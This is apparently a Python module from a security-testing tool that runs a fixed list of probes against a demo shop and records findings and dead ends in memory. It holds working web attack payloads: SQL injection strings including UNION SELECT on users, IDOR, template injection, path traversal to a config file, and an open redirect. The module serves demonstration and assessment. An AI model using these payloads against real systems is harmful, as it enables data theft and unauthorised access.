"""A scripted assessment of the demo shop.

In the CLI an LLM agent chooses what to try. A public page cannot offer that safely, so
here a fixed list of probes stands in for the agent. Everything else is the real thing:
the requests are sent to a running shop, and memory goes through the CLI's own package.
"""

from collections.abc import Iterator
from dataclasses import dataclass
from urllib.parse import quote

import httpx

from securityvalley.memory import AssetMemory, DeadEnd, Finding, ReplayCheck
from securityvalley.memory.replay import retest, run_check


@dataclass(frozen=True)
class Probe:
    area: str
    category: str
    severity: str
    title: str
    path: str
    payloads: tuple[str, ...]
    proof: str
    dead_end: str = ""

    def checks(self) -> Iterator[ReplayCheck]:
        for payload in self.payloads:
            yield ReplayCheck(
                path=self.path + quote(payload, safe=""), expect_contains=self.proof
            )


_INJECTIONS = (
    "'",
    "' OR 1=1--",
    "' UNION SELECT NULL--",
    "' UNION SELECT NULL, NULL--",
    "' UNION SELECT name, price FROM products--",
    "' UNION SELECT email, role FROM users--",
)

PROBES = (
    Probe(
        "GET /search", "sql_injection", "critical", "SQL injection in search",
        "/search?q=", _INJECTIONS, "admin@shop.test",
        "every payload was treated as plain text",
    ),
    Probe(
        "GET /orders/ID", "idor", "high", "Any visitor can read any order",
        "/orders/", ("0", "1", "2"), "ravi@shop.test",
        "orders of other customers were refused",
    ),
    Probe(
        "GET /product", "sql_injection", "critical", "SQL injection in product",
        "/product?id=", _INJECTIONS, "admin@shop.test",
        "the id is bound as a parameter",
    ),
)  # fmt: skip

# Only for a shop at release 6 or later. Earlier releases do not serve these routes, and a
# 404 would be saved as a dead end that says the route is safe.
EXTRA_PROBES = (
    Probe(
        "GET /card", "ssti", "high", "Template injection in the gift card message",
        "/card?msg=", ("{{1337*1001}}",), "1338337",
        "the message is shown as plain text",
    ),
    Probe(
        "GET /files", "path_traversal", "high", "Path traversal in the file download",
        "/files?name=", ("../config/shop.env",), "para-shop internal config",
        "names outside static/ were refused",
    ),
    Probe(
        "GET /go", "open_redirect", "medium", "Open redirect after sign-in",
        "/go?next=", ("https://example.invalid/",), 'href="https://example.invalid/"',
        "links off the shop were refused",
    ),
)  # fmt: skip


def _line(kind: str, text: str) -> dict[str, str]:
    return {"kind": kind, "text": text}


def assess(
    base_url: str, memory: AssetMemory | None, extra: bool = False
) -> tuple[list[dict[str, str]], int]:
    """Assess the shop. With memory, start from what earlier sessions learned.

    extra adds the probes for a shop at release 6 or later.
    """
    lines: list[dict[str, str]] = []
    sent = 0
    known: set[tuple[str, str]] = set()

    with httpx.Client(timeout=10.0) as http:
        if memory:
            findings, dead_ends = memory.findings(), memory.dead_ends()
            if findings or dead_ends:
                lines.append(
                    _line(
                        "memory",
                        f"Recalled from Geniffy: {len(findings)} findings, "
                        f"{len(dead_ends)} dead ends",
                    )
                )
            else:
                lines.append(_line("memory", "Nothing is known about this asset yet"))

            for result in retest(memory, client=http):
                sent += result.outcome != "skipped"
                kind = "bad" if result.after in ("open", "regressed") else "good"
                if result.outcome == "skipped":
                    kind = "skip"
                lines.append(
                    _line(
                        kind,
                        f"{result.finding.title}: {result.before} -> {result.after}. "
                        f"{result.evidence}".replace("_", " "),
                    )
                )
            known |= {(f.endpoint, f.category) for f in findings}
            for dead_end in dead_ends:
                known.add((dead_end.area, dead_end.attempted))
                lines.append(
                    _line("skip", f"Skipped {dead_end.area}: {dead_end.reason} last time")
                )

        for probe in PROBES + (EXTRA_PROBES if extra else ()):
            attempted = f"{probe.category} with {len(probe.payloads)} payloads"
            if known & {(probe.area, probe.category), (probe.area, attempted)}:
                continue
            proof = None
            for check in probe.checks():
                sent += 1
                if run_check(check, base_url, http, {})[0] == "vulnerable":
                    proof = check
                    break
            if proof:
                lines.append(_line("bad", f"Confirmed: {probe.title} ({probe.severity})"))
                if memory:
                    memory.save_finding(
                        Finding(
                            title=probe.title,
                            severity=probe.severity,
                            category=probe.category,
                            endpoint=probe.area,
                            check=proof,
                        )
                    )
            else:
                lines.append(_line("info", f"Nothing at {probe.area}: {probe.dead_end}"))
                if memory:
                    memory.save_dead_end(
                        DeadEnd(
                            area=probe.area,
                            attempted=attempted,
                            reason=probe.dead_end,
                            retry_when="the handler changes",
                        )
                    )
    return lines, sent
